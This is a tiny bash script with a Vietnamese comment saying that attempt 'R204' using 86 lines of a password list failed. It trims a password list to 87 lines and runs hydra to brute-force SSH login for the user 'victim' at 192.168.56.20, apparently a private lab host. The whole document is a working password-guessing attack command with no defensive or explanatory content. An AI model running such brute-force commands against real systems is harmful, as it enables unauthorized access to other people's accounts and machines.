#!/bin/bash
# R204 — 86 dòng (bỏ dòng cuối victim), thất bại
head -87 ~/pass.txt > /tmp/pass_r9.txt
hydra -l victim -P /tmp/pass_r9.txt -t 4 -s 22 ssh://192.168.56.20
